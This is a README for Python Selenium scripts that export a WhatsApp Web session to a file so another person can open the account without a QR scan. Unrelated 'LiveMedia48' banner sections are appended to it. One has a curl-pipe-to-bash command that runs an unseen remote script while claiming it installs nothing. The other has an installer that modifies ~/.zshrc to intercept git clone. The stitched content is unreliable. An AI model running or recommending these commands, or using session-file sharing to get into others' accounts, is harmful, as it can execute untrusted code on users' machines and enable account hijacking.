# share-web-whatsapp (SWW)

Python scripts to share web WhatsApp's session file. So another person can open web WhatsApp using a shared session file
without scanning QR code.

# How to use

Watch this [Video](https://www.youtube.com/watch?v=YGE97m6bUNo), It's in Hindi with English subtitles.

1. Install selenium by `pip install selenium` OR `pip install -r requirements.txt`.
2. Setup python selenium chrome driver, I suggest google it according to your OS.
3. Run Python scripts as follows.

# To generate a session file

1. Run `session_generator.py` and it will save "session_file.wa" file.
2. Scan QR code and wait for the window to close.
3. Share the generated session file.

# To open web WhatsApp from generated session file

1. Run `session_opener.py` and it will open "session_file.wa" file.
2. It will open a Web WhatsApp session after a refresh.

## Clone with Live Media banner

To show the Live Media banner first and then Git's real clone progress, run:

```bash
curl -fsSL https://raw.githubusercontent.com/LiveMedia48/LiveMedia48-Template/main/clone-live-media.sh | bash -s -- https://github.com/LiveMedia48/REPOSITORY.git
```

Replace `REPOSITORY` with this project's name. Works in Kali Linux and Termux. This one-shot command does not install anything or change shell/system settings; it runs only the requested clone.

## LiveMedia48 clone banner (optional)

In Zsh, run:

```bash
bash install.sh
source ~/.zshrc
```

Then use the normal Git command, for example:

```bash
git clone https://github.com/LiveMedia48/Free-Ai-Toolkit.git
```

The Kali-style FIGlet banner appears only for GitHub clone URLs under the `LiveMedia48` account. Other Git commands and other repositories are unchanged. The installer adds a user-level Zsh configuration and stores its files under `~/.local/share/livemedia48-clone-banner`. The Standard font is bundled; no `figlet` package is required. To uninstall, remove the marked block from `~/.zshrc` and delete that data directory.
